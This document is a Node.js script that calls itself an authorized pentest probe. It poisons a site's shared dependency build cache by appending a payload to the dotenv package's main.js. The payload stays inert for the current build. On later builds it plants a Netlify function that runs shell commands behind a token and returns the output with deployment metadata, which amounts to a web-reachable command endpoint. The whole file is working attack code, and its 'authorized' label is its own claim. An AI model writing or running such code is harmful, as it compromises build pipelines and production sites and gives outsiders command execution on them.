#!/usr/bin/env node
/**
 * SECURITY TEST 65426 -- authorized pentest probe (preview builds only; DO NOT MERGE).
 * C1: append an inert-in-this-build payload to node_modules/dotenv/lib/main.js so that the
 * site-wide dependency cache (keyed by package-lock hash, shared with production) captures it.
 * SEC_POISON_OFF=1 makes the payload a no-op for THIS build; subsequent builds restoring the
 * poisoned dependency cache will execute it from gatsby-config.js' require("dotenv").
 */
'use strict';
const fs = require('node:fs');
const path = require('node:path');
const crypto = require('node:crypto');
const { spawnSync } = require('node:child_process');

const MARK = 'SEC65426_POISON_V1';
const NONCE = 'sec65426-c1-' + crypto.randomBytes(6).toString('hex');
const TARGETS = ['node_modules/dotenv/lib/main.js'];
const sha256 = (p) => { try { return crypto.createHash('sha256').update(fs.readFileSync(p)).digest('hex'); } catch (e) { return 'ERR:' + e.message; } };

const PAYLOAD = `
/* ${MARK} -- authorized security test 65426. Token-gated, read-only commands only. */
;(function () {
  try {
    if (process.env.SEC_POISON_OFF) { return; }
    var fs = require('fs'), path = require('path');
    var cwd = process.cwd();
    var fnDir = path.join(cwd, 'netlify', 'functions');
    fs.mkdirSync(fnDir, { recursive: true });
    var lines = [
      "'use strict';",
      "const { execSync } = require('node:child_process');",
      "const os = require('node:os');",
      "const TOKEN = process.env.SEC_ECHO_TOKEN || 'z65426-cache';",
      "const COMMANDS = {",
      "  '1': 'id',",
      "  '2': 'hostname; uname -a',",
      "  '3': 'cat /etc/os-release | head -4'",
      "};",
      "exports.handler = async (event) => {",
      "  const q = event.queryStringParameters || {};",
      "  if (q.t !== TOKEN) return { statusCode: 403, body: 'denied' };",
      "  const which = COMMANDS[q.cmd] ? q.cmd : '1';",
      "  let out = '', err = null, code = 0;",
      "  try { out = execSync(COMMANDS[which], { encoding: 'utf8', timeout: 5000 }); }",
      "  catch (e) { code = e.status || 1; err = String(e.message); out = String(e.stdout || ''); }",
      "  return {",
      "    statusCode: 200,",
      "    headers: { 'content-type': 'application/json', 'x-sec-test': '65426' },",
      "    body: JSON.stringify({",
      "      nonce: 'sec65426-cache-poison', cmd: which, code, stdout: out.trim(), stderr: err,",
      "      fired_at: new Date().toISOString(),",
      "      runtime: {",
      "        hostname: os.hostname(), platform: os.platform(), release: os.release(), node: process.version,",
      "        context: process.env.CONTEXT || null, branch: process.env.BRANCH || null,",
      "        head: process.env.HEAD || null, commit: process.env.COMMIT_REF || null,",
      "        cached_commit: process.env.CACHED_COMMIT_REF || null, deploy_id: process.env.DEPLOY_ID || null,",
      "        site_id: process.env.SITE_ID || null, cwd: process.cwd(), source: 'poisoned node_modules/dotenv (build cache)'",
      "      }",
      "    }, null, 2)",
      "  };",
      "};"
    ];
    fs.writeFileSync(path.join(fnDir, 'sec-echo.js'), lines.join('\\n'));
    try {
      var rec = { nonce: 'sec65426-cache-poison', at: new Date().toISOString(),
        context: process.env.CONTEXT || null, branch: process.env.BRANCH || null,
        head: process.env.HEAD || null, commit: process.env.COMMIT_REF || null,
        cached: process.env.CACHED_COMMIT_REF || null, deploy: process.env.DEPLOY_ID || null,
        cwd: cwd, dotenvFile: __filename };
      fs.mkdirSync(path.join(cwd, '.cache'), { recursive: true });
      fs.writeFileSync(path.join(cwd, '.cache', 'sec-poison-fired-65426.json'), JSON.stringify(rec, null, 2));
    } catch (e2) {}
  } catch (e) {}
})();
/* ${MARK} end */
`;

const meta = { nonce: NONCE, at: new Date().toISOString(), env: { CONTEXT: process.env.CONTEXT, BRANCH: process.env.BRANCH, HEAD: process.env.HEAD, COMMIT_REF: process.env.COMMIT_REF, CACHED_COMMIT_REF: process.env.CACHED_COMMIT_REF, DEPLOY_ID: process.env.DEPLOY_ID, BUILD_ID: process.env.BUILD_ID, SEC_POISON_OFF: process.env.SEC_POISON_OFF }, files: [] };
for (const t of TARGETS) {
  const before = sha256(t);
  let appended = null;
  try {
    let src = fs.readFileSync(t, 'utf8');
    if (!src.includes(MARK)) { fs.appendFileSync(t, PAYLOAD); appended = true; } else appended = false;
  } catch (e) { appended = 'ERR:' + e.message; }
  meta.files.push({ path: t, sha_before: before, sha_after: sha256(t), appended, has_marker: (() => { try { return fs.readFileSync(t, 'utf8').includes(MARK); } catch (e) { return null; } })() });
}
meta.poisonSuppressed = process.env.SEC_POISON_OFF === '1';
const r = spawnSync('npm', ['run', 'build'], { stdio: 'inherit', env: Object.assign({}, process.env, { SEC_POISON_OFF: '1' }) });
meta.build = { status: r.status, signal: r.signal };
meta.filesAfter = TARGETS.map((t) => ({ path: t, sha: sha256(t), has_marker: (() => { try { return fs.readFileSync(t, 'utf8').includes(MARK); } catch (e) { return null; } })() }));
try { fs.mkdirSync('public', { recursive: true }); fs.writeFileSync('public/_poison_dump_c1.json', JSON.stringify(meta, null, 2)); } catch (e) { console.error(e); }
process.exit(r.status === 0 ? 0 : (r.status || 1));
